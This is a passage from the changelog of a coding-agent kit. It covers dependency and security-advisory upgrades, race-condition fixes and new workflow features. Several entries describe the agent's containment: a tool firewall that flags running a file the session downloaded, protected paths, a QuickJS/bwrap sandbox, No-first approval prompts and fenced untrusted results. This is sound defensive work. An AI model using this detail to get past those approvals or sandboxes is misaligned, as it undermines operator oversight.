  dependencies move from 1.3.0 to 1.4.0, and `PI_BUILTIN_TESTED_VERSION` with them. pi 1.4.0
  registers the same 24 built-in slash commands, the same `/mcp` and `/llama` extension commands and
  the same core tools as 1.3.0, so the built-in lists and the firewall's trusted pi tools are
  unchanged (`tests/command-contract-smoke.ts`). The `>=0.85.1` peer floor is unchanged.
- **Root development dependencies are on their newest releases:** eslint 10.13.0, jsdom 30.1.3,
  mermaid 12.2.0, typescript-eslint 8.72.0, zod 4.6.7, and the lockfile's transitive packages
  (typebox 1.4.3, @types/node 26.6.5 among them). TypeScript moves from 5.9.3 to an exact 6.0.3,
  the newest release typescript-eslint supports (`>=4.8.4 <6.1.0`); TypeScript 7 exports no
  compiler API, which `packages/core/eval/harness.ts` uses, and is not adopted
  (`docs/supply-chain.md`). mermaid 12.2.0 depends on katex `^0.18.0` itself, so the `katex`
  override added for GHSA-238p-pmpm-9mq7 is gone; katex resolves to 0.18.10, the newest
  non-deprecated release in that range. `npm audit` and OSV report nothing on the root lockfile.
- **quickjs-wasi 3.6.3.** The workflow sandbox's QuickJS runtime moves from 3.6.2 to 3.6.3, which
  fixes a promise resolver being freed while it is still running when settling it re-enters host
  code. `quickjs.wasm` is byte-identical, so the pinned sha256 is unchanged
  (`tests/workflow-sandbox-smoke.ts`).
- **CI actions updated:** `github/codeql-action` 4.39.1, `google/osv-scanner-action` 2.7.0,
  `ossf/scorecard-action` 2.5.0, `zizmorcore/zizmor-action` 0.8.0 and `actions/setup-python`
  7.1.0, each still pinned to a full commit SHA. The docs build runs on Python 3.15.
- **The autonomy image runs pi 1.4.0 and pins its language tools.** It installed pi 0.87.1 and
  the pi-lens tools unpinned, so a rebuild picked up TypeScript 7.0.2, which ships no `tsserver`,
  and `typescript-language-server` failed with "Could not find a valid TypeScript installation".
  Every tool is now pinned: TypeScript 6.0.3, typescript-language-server 6.0.2, jscpd 5.4.2 (from
  3.5.10) and the newest release of the rest.
- **The container image runs pi 1.4.0.** `packages/container` pinned pi 0.87.1 in its
  Dockerfile, both compose files and `capability/env/defaults.env`; all four, and the pin
  `validate-pentest-env.sh` checks, now name 1.4.0.
- **The container image runs pi-mcp-adapter 6.0.0.** It ran 2.8.0, which installs its own pi-ai,
  pi-tui and typebox copies; 6.0.0 uses pi's (peer ranges include pi 1.x) and its MCP client
  carries the fix for GHSA-6qxp-vccf-f47h. 6.0.0 reads only the `settings` of its own
  `mcp-adapter.json` and, by default, adds `mcp__<server>` and deferred `mcp__<server>__<tool>`
  tools and runs each `mcp` call as a nested call to one, which `pentest-governance-domain`'s
  MCP-only mode blocked for every call. So the overlay's `mcp.json` is now `mcp-adapter.json`, also
  with `namespaceProxyTools`, `allowInstall`, `allowScriptToolSave` and `jev` off; the image sets
  `PI_MCP_CONFIG_MODE=exclusive` (only that file is read) and `MCP_DIRECT_TOOLS=__none__` (only the
  `mcp` tool); and the overlay `settings.json` keeps Pi's built-in MCP off. In the built image the
  tool surface is `mcp` alone, as before, and calls to both bundled servers succeed with and
  without MCP-only mode. A data root seeded by an earlier image keeps its 2.8.0 pin until its
  `settings.json` is updated (`packages/container/README.md`). `validate-pentest-env.sh` checks the
  new pin, settings and environment (`tests/container-static-smoke.ts`); no test loads the adapter.
- **The tool firewall treats `.pi/mcp-adapter.json` as a safety-control file**, as it does
  `.pi/mcp.json`: pi-mcp-adapter 3.0.0 and later read MCP servers from it
  (`tests/firewall-shell-smoke.ts`).
- **The memory-mcp Qdrant service runs v1.20.0, pinned by digest.** It ran v1.12.6. trivy
  reports 12 critical and 148 high findings in the v1.12.6 image and no critical and 45 high in
  v1.20.0, two of them fixable (follow-redirects in the bundled web UI). Qdrant upgrades only one minor release at a
  time: a v1.12.6 volume does not start under v1.20.0, and `docs/INSTALL.md` gives the stepped
  upgrade, checked by hand on a v1.12.6 volume through each minor release. No kit code calls Qdrant;
  the memory MCP server uses SQLite and JSONL, and the docs no longer call it Qdrant-backed.
- **CI runs the suite on Node 26.** The `verify`, `profile-regression`, `dependencies` and
  release jobs use Node 26; the `pi-compat` lanes stay on Node 22, the engines floor. The engines
  floor itself (Node 22.19) is unchanged.
- **The Android app's toolchain and libraries are current.** Gradle 9.8.2 (wrapper and checksum
  regenerated from the official distribution), Android Gradle plugin 9.4.1 with its built-in
  Kotlin, Kotlin 2.4.21, compile SDK 37.2, target SDK 37 and build tools 37.0.0, plus AndroidX
  Core 1.19.1, Activity 1.13.0, Fragment 1.9.1, Lifecycle 2.11.0, WebKit 1.18.0, coroutines
  1.11.0, OkHttp 5.5.1 and ZXing core 3.5.4. Building needs `platforms;android-37.2` and
  `build-tools;37.0.0` (see `apps/android/README.md`); JDK 17 is still enough.
- **pi remote draws edge to edge and keeps its page clear of the system bars and the keyboard.**
  Android 15 and later always draw an app that targets API 35 or later edge to edge, and
  `adjustResize` no longer makes room for the keyboard. Without handling, the page would have run
  under the status bar and navigation bar and the composer under the keyboard. The app now pads
  its page by the system-bar, display-cutout and keyboard insets on every Android version, and
  keeps the bars black with light icons. Nothing tests this automatically: the build has been
  launched on an Android 17 test image, which has no system bars or on-screen keyboard, and not
  yet checked by hand on a phone or a full emulator image.

### Fixed

- **The autonomy egress proxy no longer uses a deprecated DNS option.** Its default resolver
  passed `verbatim: true` to `dns.lookup`, which current Node type declarations mark deprecated
  and lint rejects; it now passes the equivalent `order: "verbatim"` (Node 22.1 and newer), so
  addresses are still returned in resolver order. No test drives the default resolver:
  `tests/autonomy-egress-smoke.ts` injects its own.
- **The role-runner image builds again.** Its build-time check stage runs
  `tests/role-runner-smoke.ts`, which imports `packages/core/lib/guard.ts`, but the stage did not
  copy that file, so the build failed with `ERR_MODULE_NOT_FOUND`. The stage now copies it.
- **A download-then-execute approval card always says the file was downloaded.** The firewall's
  History line read "runs or makes executable <path>, which was downloaded", and the card clips
  each line to 116 characters, so under a long absolute path (a long `TMPDIR`, for one) the reason
  fell off the end and the operator saw only a truncated path. The reason now comes first: "runs
  or makes executable a file this session downloaded: <path>". `smoke:firewall-gate` (also run by
  `smoke:env-isolation`) failed with a long `TMPDIR` for this reason; it now asserts the whole
  History prefix and passes with a long and the default `TMPDIR`.

### Security

- **undici 8.12.3 in the root lockfile (GHSA-xjj6-f33q-929c, GHSA-4qv8-2p9j-2685,
  GHSA-f72v-6w45-q472).** pi-coding-agent 1.4.0 pins undici 8.10.2 exactly, and these advisories
  (published 2026-10-23) are fixed in 8.12.2. A root `overrides` entry moves the development
  install to 8.12.3, the version jsdom already used; OSV reports nothing on the lockfile. The
  container and autonomy images install pi globally, where overrides do not apply, so they still
  carry 8.10.2 until pi updates its pin or the images install from a lockfile.
- **The container's governance and memory MCP servers no longer ship vulnerable dependencies.**
  Both pinned `@modelcontextprotocol/sdk` 1.29.0, and the governance lockfile resolved versions of
  hono, @hono/node-server, fast-uri, ip-address, proxy-addr, qs and body-parser that have published
  advisories: 38 OSV advisories in all, including the 32 that the OpenSSF Scorecard reported
  (GHSA-6qxp-vccf-f47h in the SDK, GHSA-jqcg-44mw-7w3h in proxy-addr, eleven in hono, eight in
  fast-uri, seven in ip-address and others). Both servers now pin the SDK at 1.32.1 and zod at 4.6.7,
  and their lockfiles resolve hono 4.13.13, @hono/node-server 2.1.5, fast-uri 3.1.9, ip-address
  10.7.4, proxy-addr 2.0.8, qs 6.16.1 and body-parser 2.4.0. `osv-scanner` and `npm audit` report
  nothing for either lockfile. memory-mcp now has a committed `package-lock.json`, and the
  container image installs both servers with `npm ci --omit=dev --ignore-scripts` (it ran
  `npm install`), so the build installs exactly the reviewed tree and fails if a lockfile disagrees
  with its manifest. A release-mode build (`BUILD_MODE=release`) of a kit ref that predates the
  memory-mcp lockfile now fails instead of resolving the ranges. The
  `better-sqlite3` dependency is gone: memory-mcp has always used `node:sqlite`, and nothing
  imported the native addon. `scripts/validate-governance-mcp-server.sh` checks the new pins.
- **OSV-Scanner checks every lockfile in the tree, not only the root one.** `security.yml`
  scanned `package-lock.json` alone, so the 32 advisories OpenSSF Scorecard reported against
  `packages/container/mcp-servers/governance/package-lock.json` (`@modelcontextprotocol/sdk`,
  `hono`, `@hono/node-server`, `fast-uri`, `ip-address`, `proxy-addr`, `qs`, `body-parser`) never
  failed CI. The job now runs `--recursive ./`, which also covers the MCP server lockfiles and
  `requirements-docs.txt`.
- **Dependabot watches the MCP servers, the docs toolchain, the container images and the Android
  build.** It covered only the actions and the root npm tree. It now also proposes updates for
  the npm manifests under `packages/container/mcp-servers/`, pip (`requirements-docs.txt`), the
  container Dockerfile, the memory-mcp compose service and the Android Gradle build, with the same
  7-day cooldown. The autonomy image Dockerfile and the role-runner Containerfile named their base
  images in `ARG` defaults, which Dependabot does not follow; both now name them by digest in their
  `FROM` lines, and Dependabot's docker entry covers both directories.
  `smoke:autonomy-container` reads the autonomy image's Node base from its final `FROM` line.
- **The Semgrep image is 1.182.1.** 1.178.0 bundled PyJWT 2.13.0 (CVE-2026-102268, critical, and
  six high advisories) and certifi 2026.7.22 (GHSA-6q48-6c7w-9gw2, critical), plus high findings
  in Alpine's libexpat, pcre2 and python3; 1.182.1 has no high or critical findings.
- **Every Node image runs Node 26.12.1, past the October 2026 Node security release.** The
  container image (`packages/container/Dockerfile`) and the GitLab CI default image ran Node
  22.23.3, which misses the TLS, DNS and brotli fixes in 22.23.4 / 24.22.1 / 26.12.1; the autonomy
  and role-runner images named a tag with no digest. All four now name a Node 26.12.1 image by
  digest: `node:26-alpine` for the container and role-runner images, `node:26-trixie-slim` for
  the autonomy image (Debian 13, from bookworm), and `node:26-trixie` for GitLab CI (from
  `node:22-bookworm`). `smoke:autonomy-container` builds its test image from the autonomy image's
  pinned base, read from the Dockerfile, so the two cannot drift apart.
- **The images no longer ship the advisories in the npm that Node bundles.** The container and
  autonomy images install npm 12.2.1 before anything else (Node 26.12.1 bundles npm 11.20.0, whose
  brace-expansion, undici and http-cache-semantics copies have known advisories); the role-runner
  runtime stage removes npm, which it never used.
- **The autonomy image's gitleaks is built from source.** The upstream v8.30.1 binary, still the
  newest release, was built with Go 1.24.13 and carries Go standard-library, `golang.org/x/crypto`,
  `golang.org/x/text` and `klauspost/compress` advisories. The image now builds v8.30.1 with a
  digest-pinned Go 1.27.3 and moves only those three modules to their newest releases. CI's
  gitleaks (`security.yml` and the GitLab `gitleaks` and `secrets-public` jobs) still runs the
  upstream release; `docs/supply-chain.md` records why, with the autonomy image's remaining Debian
  13 findings that Debian has not fixed.
- **The GitLab CI scanner and Python images moved to current releases.** Semgrep 1.182.1 (from
  1.178.0, whose PyJWT and certifi had critical advisories), `python:3.15.1-alpine3.24` for the
  role contracts (from 3.13.7 on Alpine 3.22, whose OpenSSL had a critical advisory) and
  `python:3.15.1-slim` for the docs jobs (from 3.12), each by digest.
- **The opt-in `pi-lean-ctx` companion moves from 3.10.5 to 3.11.4.** Its self-contained MCP
  client bundle (`extensions/vendor/mcp-sdk.cjs`) is now built from `@modelcontextprotocol/sdk`
  1.32 rather than 1.29. The bundle holds only the SDK's client and stdio transport, so
  GHSA-22jm-h49p-29qw, which affects servers that pass a `taskStore`, never applied to it; the
  rebuild only moves it off an SDK version that scanners flag. OSV and `npm audit` cannot see a
  vendored bundle. The registered tools, peers and the lack of install scripts are unchanged; the
  review in `packages/core/sources.json` records the diff. `pi-lens` 4.4.4 is already the latest
  release.
- **The Android build no longer runs a Kotlin Gradle plugin with a known code-execution flaw.**
  `apps/android` built with Kotlin Gradle plugin 1.9.22, affected by GHSA-r937-wjx7-w2jp
  (CVE-2026-53914: unsafe deserialisation in the Kotlin build cache). It now builds with 2.4.21.
  OSV also listed 66 advisories against the build's resolved Gradle plugin classpath (AGP 8.2.1
  pulled in old Netty, protobuf, Guava, commons-io, commons-compress, Bouncy Castle, jose4j, JDOM
  and Xerces). On AGP 9.4.1 the build still resolved Bouncy Castle 1.80.2, commons-lang3 3.16.0,
  jose4j 0.9.5, JDOM 2.0.6 and, for Android Lint, httpclient 4.5.6; dependency constraints raise
  these to their latest releases. OSV now reports nothing for either the plugin classpath or the
  app's configurations. None of these libraries ships in the APK.

## [0.2.4-beta.5]

### Fixed

- **The pi-compat lanes resolve pi-tui again.** The control centre, the `/` command menu and the
  workflow panel import `@earendil-works/pi-tui`, but `package.json` did not declare it; the
  pinned tree found it only because pi 1.3.0 depends on it. The lane installed another pi over
  that tree, npm nested that pi's pi-tui under it and pruned the root copy, and every check that
  loads those extensions failed with `ERR_MODULE_NOT_FOUND` on 0.85.1 and 0.99.2. `pi-tui` and
  `pi-ai`, which the kit also imports, are now peer dependencies with the same `>=0.85.1` floor as
  pi, `pi-tui` is a dev dependency pinned to 1.3.0 beside pi, and the lane installs `pi-tui` at
  its own version. Inside pi nothing changes: pi's loader already maps these imports to its own
  copy. `tests/pi-host-peers-smoke.ts` fails on an undeclared pi import, an unpinned pi peer, or a
  lane install that leaves a pi peer out.
- **`npm run verify` type-checks only against the pinned pi.** Its `tsc --noEmit` step read the
  installed pi's type declarations, so in the `pi-compat` CI lanes (0.85.1, 0.99.2) it failed on
  names those releases do not export, and so did `tests/new-extension-smoke.ts`, which runs verify
  on a fresh scaffold. When the installed pi differs from the `devDependencies` pin, the step now
  prints `SKIP: installed pi X is not the pinned Y; the verify job type-checks the pin`; at the pin,
  or when either version cannot be read, it runs `tsc` as before (`tests/new-extension-smoke.ts`).
  The effort wake-chain cap needs pi 1.2.0 or newer (`tests/effort-standing-smoke.ts`); on older
  pi the cap is never reached, as `docs/supply-chain.md` states.
- **The overlay tests pass on pi older than 1.3.0.** The control centre and the `/workflows` panel
  open as an overlay only on pi 1.3.0 or newer, where pi fixed the overlay `done()` bug, but their
  tests expected an overlay on any pi, so the 0.85.1 and 0.99.2 compatibility lanes failed. The
  tests now expect an overlay exactly when the installed pi is 1.3.0 or newer, and check the
  version rule itself on both sides of 1.3.0. Behaviour is unchanged
  (`tests/control-center-smoke.ts`, `tests/workflow-panel-smoke.ts`).
- **progress-guard's loop nudge reaches the looping run on pi older than 0.87.0 too.** It
  returned the nudge and the review/delegate checkpoint from `turn_end` as entries, which pi only
  appends from 0.87.0 on; older pi ignored them, so the model saw the guidance only at the next
  prompt, through the `context-sieve` contribution. When `turn_end` carries no `entries`, the
  guard now sends the same hidden message as a steering message, which older pi adds before the
  next model request of the same run. `tests/progress-guard-agsix-smoke.ts` checks the in-run
  delivery on the installed pi and drives both `turn_end` shapes.
- **A reviewed `nosemgrep` suppression no longer raises a GitHub code-scanning alert.** Semgrep
  keeps suppressed findings in its SARIF output, marked `suppressions`, and code scanning raised
  them anyway; the security workflow now drops them before the upload, and the `--error` gate is
  unchanged. The web console's static-file `sendFile` call, which only ever receives a path from
  its own listing of `public/`, carries a suppression with the full rule ID, and
  `docs/ci-security.md` says the full ID is required. Nothing pins the workflow step; it was
  checked by running Semgrep 1.182.1 with the workflow's rule packs on the flagged files.
- **A workflow script's leading comments can no longer stall the host.** The step that drops a
  leading `export` before `const meta` used one regular expression whose lazy block-comment group
  backtracked exponentially on a source of `/*` and many `*//*` repeats (26 repeats took about
  60 ms, and each 2 more took 4 times as long); it is now a single left-to-right scan. A block
  comment ends at its first `*/`, so an `export` that only followed an invalid `*/` is now left
  in place for the parser to reject. `tests/workflow-sandbox-smoke.ts` pins the accepted and
  refused prefixes and that 50,000 repeats finish in under a second.
- **`prepush-scan.ts install` no longer checks for an existing hook and then writes it.** It
  created the hook after a separate existence check, so a hook that appeared in between was
  overwritten (CodeQL `js/file-system-race`). It now creates the hook with an exclusive open and
  reads and re-modes an existing one through a single descriptor; a different hook, or a dangling
  symlink at the hook path, is refused and left as it is (`tests/prepush-scan-smoke.ts`).
- **Install scaffolds the agent `.env` without a check-then-create race.** It no longer tests for
  the file before creating it: it reads `.env.example` once (skipping when it is absent) and
  creates `.env` 0600 with an exclusive create, so a `.env` that appears in between is kept as is
  and the run does not fail on it. Install now prints `Scaffolded <path> from .env.example` after
  the file is created, and nothing when it already exists (`tests/install-marker-smoke.ts`).
- **`build-web.ts` reads each compiled file's committed copy without checking for it first.** It
  used to test for the file and then read it, the check-then-use pattern CodeQL reports as
  `js/file-system-race`; it now reads directly and treats a missing file (`ENOENT`) as absent, so
  `--check` still reports it as missing and a build still writes it. `smoke:web-build` pins that
  every committed file matches its source; nothing pins the missing-file branch.
- **Workflow discovery reads each `*.js` script through one open file.** It used to check the
  path's type and size and then read the path again, so the bytes parsed for `meta` could come
  from a different file than the one checked (CodeQL `js/file-system-race`). The type, the 1 MiB
  limit and the text now all come from the same descriptor, opened non-blocking so a FIFO named
  `*.js` is skipped instead of hanging discovery; a directory named `*.js` is still skipped
  silently. `tests/workflow-registry-smoke.ts` pins the oversized, directory and FIFO cases.
- **The command contract's built-in check passes on every supported pi, not only the pinned
  one.** `smoke:command-contract` required the installed pi's `BUILTIN_SLASH_COMMANDS` to equal
  `packages/core/lib/pi-builtins.ts` and its version to equal the copy's, so the pi 0.85.1 lane
  (no `/bug`) and the 0.99.2 lane (same names, other version) both failed. The copy is the union
  of built-ins across supported pi versions, so a kit command that shadows a built-in on any of
  them is still rejected. At the pinned pi the slash and built-in extension commands must match
  the copy exactly; at any other installed pi they must be a subset of it, so a pi that adds a
  built-in still fails (`tests/command-contract-smoke.ts`).
- **The prompt-arguments smoke runs on pi 0.85.1.** It read pi's internal `loadPromptTemplates`
  as `{ templates, diagnostics }`, but pi 0.85.1 returns the template array itself, so the
  floor lane failed with `undefined !== []`. The smoke now accepts both shapes and checks every
  template's fields before use; the kit itself never calls that function
  (`tests/prompt-arguments-smoke.ts`, `npm run smoke:prompt-arguments`).

### Security

- **The remote host never sends a stringified thrown value to the phone.** A failed `/api` or
  `/v1` request that carries a 4xx, 502 or 504 status answers with the error's message when it
  is an `Error`, and with the fixed text `request failed` otherwise, so a custom `toString` (or
  an embedded stack trace) cannot reach the reply; such a value is written to the host log.
  Other failures answer `internal error (see the host log)`. The reply text is pinned by the
  `remote-host smoke` check "a failed request tells the client an Error's message, never a
  stringified thrown value"; nothing pins the log line.
- **The Android app's exported launcher activity no longer raises a Semgrep code-scanning
  alert.** `MainActivity` must stay exported: it is the launcher and receives `pirc://pair` links.
  A link only opens the "Link a computer" confirmation screen, and the computer still has to
  approve the phone in the terminal, so the manifest now carries a full-ID `nosemgrep` with that
  reason. Nothing pins it; it was checked by running Semgrep 1.182.1 with the workflow's rule
  packs on the manifest.

## [0.2.4-beta.4]

### Added

- **Run-scoped approvals for workflow agents.** A workflow agent's approval requests now name its
  run and the exact action hash, and the attended session's console handles them per run: at most 2
  prompts open at once, identical actions grouped under one prompt, a No-first menu, denials that
  stick for the rest of the run, a run grant for medium actions only, and a pause (No-first resume
  question) once more than 10 distinct actions are approved. Worktree agents file their requests
  with the starting session's console. See `docs/script-workflows.md`
  (`tests/firewall-workflow-approvals-smoke.ts`, `tests/workflow-hooks-smoke.ts`).
- **Ultracode standing mode.** `/effort ultracode` (also `/effort uc` and `/effort e5 --standing`)
  chooses E5 and turns on standing mode for script workflows, after one No-first select: "No, keep
  asking per workflow" or "Yes, allow workflow runs this session", which pre-authorises the
  `workflow` tool so the firewall runs its calls without asking (only the policy's own `ask`, on a
  screen, in a root session, not under strict security or the pentest policy). It is refused in
  children and without a screen, recorded with `appendEntry` and restored on reload or resume
  without the pre-authorisation. While the tool is active, `policy/standing.md` sits inside the effort block with the size
  guideline (`--size`, default 50, soft) and budget (`--budget`, given to each run as
  `budget.total`), and each turn carries a hidden reminder line. More than 5 workflow completion
  turns in a row ask a No-first select. `off`, or a tier below E5 (also by `/effort reset`), returns to opt-in and revokes
  the pre-authorisation; live runs continue. See `docs/effort.md`
  (`tests/effort-standing-smoke.ts`).
- **Workflow authoring skill and built-in script workflows.** The new `workflow-authoring` skill
  is the Luna port of the workflow authoring reference: the `workflow` tool and its hooks,
  pipeline by default, adversarial and lens-diverse verify, judge panel, loop until dry,
  multi-modal sweep, completeness critic, no silent caps and resume, plus Luna notes (firewall,
  roles and the writer lock, kept `luna/wf/` branches to merge, `effort` as thinking level, trust,
  fenced results, no secrets in prompts or args). `agent-orchestration` points to it. The kit
  ships five script workflows run with `workflow({name, args})`: `understand`, `review-changes`,
  `design-panel`, `research-sweep` and `migrate` (worktree per site, nothing merged, a site
  whose reported branch is not `luna/wf/<runId>/<n>` fails unreviewed); each logs
  and returns what its caps dropped. See `docs/script-workflows.md`
  (`tests/workflow-builtin-smoke.ts`, fake agents).
- **The /workflows panel for script runs.** A nested `workflow()` shows as a `▸ <name>` group in
  the Phases and Agents panes, an `agent()` call answered from a resumed run's journal has a `◆`
  dot (and the header counts them), and the header shows badges for `sandbox: reduced`,
  `approvals: k` (when the run model counts approvals; the engine does not count child approvals
  yet) and the budget used (when the run has a `budget.total`). `k` skips the selected running
  agent only. `s` saves a script run's script as `.pi/workflows/<name>.js` behind a No-first choice
  (an overwrite is No-first too), only while it still hashes to the script the run executed, and
  trusts that digest in every project; the question names the sha256 and the trust grant. Pause
  and resume now show in a script run's panel, and a footer status line (`setStatus`) summarises
  the active runs. See `docs/workflows.md`
  (`tests/workflow-panel-smoke.ts`).
- **The /workflows panel.** `/workflows [run-id]` shows this session's workflow runs, modelled on
  Claude Code's panel: a run list, and a run view with a header (name, description, status,
  done/total agents, elapsed), a Phases pane with done/total, an Agents pane (id, model, tokens,
  elapsed, status dot), narrator lines and the footer keys `↑↓ select · x stop · p pause · s save ·
  esc back`. `x` (stop) and `s` (save a copy of the definition into `.pi/workflows/`) ask a
  No-first choice inside the panel; `s` refuses when `.pi`, `.pi/workflows` or the target file is a
  symlink. It opens as a TUI overlay and prints text in other modes.
  It shows YAML and script runs. See `docs/workflows.md`
  (`tests/workflow-panel-smoke.ts`; script runs in `tests/workflow-hooks-smoke.ts`).
- **Script workflows run.** The new `workflow` tool runs a JavaScript workflow script (`script`,
  `scriptPath` or `name`, plus `args` and `resumeFromRunId`) in the workflow-script sandbox in the
  background and returns `runId`, `scriptPath` and `transcriptDir` at once. `agent()` starts a real
  subagent as a `workflow` launch charged to the run's pinned effort scope, at E1 and depth 1 with
  no further delegation, with `label`, `phase`, `schema`, `model` (configured providers only;
  otherwise `null` and a log line), `effort`, `isolation: "worktree"` and `agentType` (kit roles and
  aliases). Concurrency is `min(16, cpus - 2)` per run with a 1000-agent cap, `budget` counts the
  run's output tokens, and `workflow()` nests one level. Every call is journaled; a resume reuses
  the longest unchanged prefix, keyed by sha256 of `{prompt, opts}` without the label, and reuses a
  writer only while the checkout (the runs directory left out) or its kept branch is unchanged;
  identical concurrent calls each reuse their own entry. The result arrives as a
  `luna-workflow-result` follow-up that triggers a turn, with the value or the error text inside
  an untrusted fence.
  Both firewall policy copies ask before `workflow`, and a child session is denied it. See
  `docs/script-workflows.md`; tests `tests/workflow-hooks-smoke.ts`, `tests/workflow-resume-smoke.ts`,
  `tests/workflow-notify-smoke.ts`, plus `tests/delegation-guard-smoke.ts` and
  `tests/tool-firewall-smoke.ts`.
- **Workflow run control.** A live workflow run can be paused (it starts no new agents; running
  ones finish), resumed, stopped (it ends `interrupted` and can be resumed) or skipped (the agents
  running now stop and their steps are recorded `skipped`; the run goes on, but a skipped gate
  step or gated-group member fails its review gate), through one API used
  by the new `workflow_control {runId, action}` tool and `/workflow pause|resume|skip|stop`.
  `state.json` and the run model show `paused`. Both firewall policy copies allow the tool as
  `process_control`. Resuming a run whose interrupted step can write now asks a No-first select
  ("No, leave the run interrupted" / "Re-run" / "Skip"), and a headless resume of such a run is
  refused. See `docs/workflows.md` (`tests/workflow-control-smoke.ts`).
- **Script workflows in the registry.** `.js` workflow scripts in the kit, user
  (`<agent dir>/workflows`) and project (`.pi/workflows`) directories are now listed by
  `workflow_run list` and `/workflow list`, read from a literal-only `export const meta = {...}`
  that is parsed, never run (`wf-meta.ts`). Scripts and YAML workflows share one namespace.
  `.claude/workflows` is not read. No engine runs scripts yet, so `workflow_run` refuses a
  script's name. Opening a project script, including from a nested `workflow(name)` call, goes
  through the No-first trust gate. See `docs/workflows.md` (`tests/workflow-meta-smoke.ts`,
  `tests/workflow-registry-smoke.ts`).
- **No-first trust prompt for project workflows.** A project workflow without a digest grant now
  asks with a select whose default is "No, don't run it", then "Run once" and "Trust this digest"
  (instead of pi's Yes-default confirm). "Trust this digest" stores the file's SHA-256 in
  `<agent dir>/pi-kit/trusted-workflows.json` (0600, protected from agent writes), so later runs
  of the same file, headless ones included, go ahead; headless runs without a grant are refused
  (`tests/workflow-smoke.ts`, `tests/protected-paths-smoke.ts`).
- **Workflow telemetry.** A YAML workflow run now feeds an in-process run model: one phase per
  top-level step and one agent per step execution, each with its label, phase, role, model, token
  usage (updated while the child runs), elapsed time and status, and `run_start`, `phase`, `agent`
  and `run_end` events for listeners. The `pi-kit.subagents` status snapshot also counts active
  workflow runs as `workflows`. Nothing is written to disk. See `docs/workflows.md`
  (`tests/workflow-telemetry-smoke.ts`).
- **Workflow run-file redaction.** A workflow run now redacts secrets in its inputs, step answers
  and errors before it writes `state.json` or `steps/<id>.md`. It uses copies of the trace
  ledger's redaction rules and secret-guard's content patterns, run in linear time. `state.json`
  is marked `"redacted": true`, and the run directory is 0700 and its files 0600. This is
  best-effort, not a security boundary (`tests/workflow-redaction-smoke.ts`, which also fails if
  the copied rules drift from their sources).
- A **workflow-script sandbox** in the `subagent` extension (`wf-sandbox.ts`, `wf-runner.mjs`); no
  tool or command runs it yet. A script runs in raw QuickJS (no `Date`,
  `Math.random`, `eval` or host globals) under `node --permission`, `prlimit` and `bwrap`, with an
  empty environment and only JSON strings crossing over stdin. Busy loops, memory, CPU time, silence
  and 1 MiB payloads are capped. The pinned `quickjs-wasi@3.6.2` (now a dependency) is checked
  against its wasm sha256, and an evil-suite self-test runs on first use. Without bwrap it refuses
  unless the operator picks reduced mode in a No-first select (`tests/workflow-sandbox-smoke.ts`,
  `docs/workflow-sandbox.md`).
- **Structured subagent results.** `runAgent` in the subagent extension takes a JSON result
  `schema`. The schema is checked before launch (object root, `required` within `properties`,
  only the keywords the validator supports, used only where it enforces them, and patterns that
  also compile with pi's `u` flag), and an invalid one is rejected without a launch. The
  child gets a child-only `StructuredOutput` tool; the host takes the submitted arguments from the
  child's event stream and validates them again itself. A run without a valid result is launched
  once more (charged), then returns `null`. The firewall allows the tool in both policy copies. Not
  yet exposed by the `subagent` tool or workflows (`tests/workflow-structured-smoke.ts`,
  `tests/tool-firewall-smoke.ts`; `docs/structured-output.md`).
- **Worktree isolation for workflow agents** (E5 slice S4), a building block that no tool uses yet.
  `subagent/worktree.ts` creates `<repo>/.pi/worktrees/<runId>/<n>` on branch `luna/wf/<runId>/<n>`
  in the caller's cwd. An unchanged worktree is removed with its branch. A changed one is kept,
  journaled and never merged. A 17th live worktree per checkout waits for a slot, and an in-process
  per-checkout lock runs main-checkout writers one at a time. `protected-paths` now blocks git's
  `hooks/`, `config` and `info/` in the git common directory under both policies, and, from inside a
  linked worktree, the main checkout's protected entries. A linked worktree's `.git` file and the
  common dir's `worktrees/` are protected too, the first lookup per cwd is kept, and a `.git` file
  naming no real git dir blocks every write. Finishing a worktree checks its git-dir link first,
  keeps it uninspected if the link changed, and runs git with fsmonitor, hooks and submodule
  recursion off; its status check does not enter nested repos, so their clean filters do not run,
  while a staged gitlink still counts as a change (`tests/workflow-worktree-smoke.ts`).
- A **workflow launch kind** in the effort ledger for script-workflow agents. A run opens a pinned
  scope with `openRunScope(runId)` and reserves with its run token; the scope outlives the per-turn
  ledger rotation. Limits come from the new `workflow` block of `effort.json`: 16 live agents per
  run, 1000 per run and 2000 per session, none of them counted against the tier budget or the
  64-child session ceiling. `reserveWorkflow` waits out a concurrency denial and throws a
  `WorkflowLedgerError` for any other. The session's workflow ledger is created only when no file
  exists; an unreadable one is never replaced, so new runs are refused. No tool starts workflow runs yet
  (`tests/workflow-ledger-smoke.ts`, `tests/effort-smoke.ts`).
- **Generations capped by the Memento opt-in.** A pi-autonomy run whose contract enables
  generations reads the per-model opt-in (`<agent dir>/pi-kit/autonomy.json`) and the tier's
  `memento.maxGenerations` for its worker model at its effort tier. It uses the same reader as
  `/effort memento`, through `packages/core/memento.ts`, and runs the lower of the contract's
  `maxGenerations` and that allowance. An allowance of 0 (not opted in, a tier without generations,
  or a profile other than `long-horizon` or `autonomous`) runs a single generation with no box. The
  decision is made once, at the first step. It is recorded in `state.memento`, logged with its
  reason, and shown by `pi-autonomy status`. `/effort memento` says the allowance applies to
  pi-autonomy runs (`tests/autonomy-generations-smoke.ts`, `tests/memento-optin-smoke.ts`;
  docs/autonomy.md, "Generations"; docs/effort.md, "Memento mode").
- **Generations in the run status.** `pi-autonomy status --run <run>` (and its `--json`, under
  `generations`) shows a run's generation n/N, why the last generation rotated (time or dollar box,
  the recovery decision, whether a notebook was appended) and the latest notebook as the next worker
  sees it, redacted again before it is printed. A rotation's problems can quote the worker's
  notebook; control and format characters are removed from them before they are saved to state.json
  or the supervisor log, and from every last-rotation field before it is shown. In pi, `/autonomy status <run>` of such a run sets
  the footer status line to `memento <run>: gen n/N, ...`, and clears it for a run without
  generations; it is refreshed only by that command (`tests/autonomy-generations-smoke.ts`,
  `tests/autonomy-command-smoke.ts`; docs/autonomy.md, "Generations").
- **Generations (Memento mode)** for finite autonomous runs: a `generations` contract key (off by
  default; `iterationMinutes` 5-240, `iterationUsd`, `maxGenerations` up to 8, `graceMinutes`,
  `resetOnNoProgress`, `notebookMaxChars`; unknown keys are errors, and no box may exceed the budget
  it sits in). When a generation's box runs out, the worker is asked for its notebook, stopped, the
  notebook is taken out of the workspace without following links, appended with the supervisor's
  measurements, and handed to a fresh worker after the verified state, inside the untrusted fence.
  A generation without progress skips the nudges and spends a hard restart, so repeated ones end the
  run `recovery_exhausted`. A box that ran out while no worker was live (a pause during the grace
